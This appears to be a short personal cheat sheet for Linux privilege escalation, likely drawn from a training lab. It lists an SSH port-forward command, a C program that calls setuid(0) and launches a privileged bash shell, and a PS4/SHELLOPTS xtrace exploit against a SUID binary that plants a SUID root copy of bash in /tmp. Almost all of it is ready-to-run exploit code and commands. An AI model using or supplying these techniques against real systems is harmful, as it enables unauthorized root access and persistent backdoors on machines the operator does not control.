## SSH Tunnel
ssh -L 10000:localhost:10000 user@host_or_ip

## Simple c service.c
     gcc -o service /home/user/tools/suid/service.c
#### code
     int main() {
             setuid(0);
             system("/bin/bash -p");
     }

### exploit using PS4
     env -i SHELLOPTS=xtrace PS4='$(cp /bin/bash /tmp/rootbash; chmod +xs /tmp/rootbash)' /usr/local/bin/suid-env2
     /tmp/rootbash -p